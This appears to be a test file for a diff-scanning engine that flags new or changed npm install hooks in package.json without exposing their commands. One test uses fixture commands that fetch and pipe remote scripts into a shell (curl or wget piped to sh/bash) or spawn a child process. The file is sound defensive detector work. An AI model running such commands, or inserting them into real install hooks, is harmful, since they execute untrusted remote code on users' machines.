import { test } from "node:test";
import assert from "node:assert/strict";
import { analyzeDiff } from "../src/engine.js";

function findings(hunk, path = "package.json") {
  const diff = `diff --git a/${path} b/${path}
--- a/${path}
+++ b/${path}
${hunk}`;
  return analyzeDiff(diff).findings.filter(f => f.rule === "install-script");
}

test("new and changed install hooks prompt one review without exposing the command", () => {
  for (const hook of ["preinstall", "install", "postinstall", "prepare"]) {
    const result = findings(`@@ -8,3 +8,3 @@
   "scripts": {
-    "${hook}": "old"
+    "${hook}": "private-command"
   }`, "packages/app/package.json");
    assert.equal(result.length, 1);
    assert.equal(result[0].line, 9);
    assert.equal(result[0].severity, "medium");
    assert.doesNotMatch(JSON.stringify(result), /private-command/);
  }
});

test("only changed hooks count when the key and command span lines", () => {
  const result = findings(`@@ -2,5 +2,5 @@
   "scripts": {
     "install": "unchanged",
     "postinstall":
-      "old"
+      "new"
   }`);
  assert.equal(result.length, 1);
  assert.equal(result[0].line, 5);
});

test("compact scripts and braces in commands", () => {
  const result = findings('@@ -0,0 +1 @@\n+{"scripts":{"test":"echo }","install":"run","postinstall":"after"}}');
  assert.equal(result.length, 1);
});

test("prepare scripts with curl, node -e, or shell pipes are flagged without leaking commands", () => {
  for (const command of [
    "curl -fsSL https://example.test/setup.sh | sh",
    "node -e 'require(\"child_process\").execSync(\"echo hi\")'",
    "wget -qO- https://example.test/bootstrap.sh | bash",
  ]) {
    const result = findings(`@@ -1,3 +1,4 @@\n   "scripts": {\n     "test": "node --test",\n+    "prepare": "${command.replace(/"/g, '\\"')}"\n   }`);
    assert.equal(result.length, 1, command);
    assert.equal(result[0].line, 3);
    assert.equal(result[0].severity, "medium");
    assert.doesNotMatch(JSON.stringify(result), /example\.test|child_process/);
  }
});

test("ignore unrelated fields, removed hooks, missing context and other files", () => {
  for (const body of [
    '{"dependencies":{"install":"1.0.0"}}',
    '{"dependencies":{"prepare":"1.0.0"}}',
    '{"config":{"scripts":{"install":"other"}}}',
    '{"scripts":{"uninstall":"run"},"install":"other"}',
    '"install":"run"',
    '{"scripts":{"install":""}}',
    '{"scripts":{"prepare":""}}',
  ])
    assert.deepEqual(findings(`@@ -0,0 +1 @@\n+${body}`), []);
  assert.deepEqual(findings(`@@ -1,3 +1,2 @@
   "scripts": {
-    "install": "removed",
     "test": "run"
@@ -9,0 +9 @@
+    "postinstall": "outside"`), []);
  for (const path of ["package-lock.json", "tests/package.json", "docs/package.json", "fixtures/package.json"])
    assert.deepEqual(findings('@@ -0,0 +1 @@\n+{"scripts":{"install":"run"}}', path), []);
});
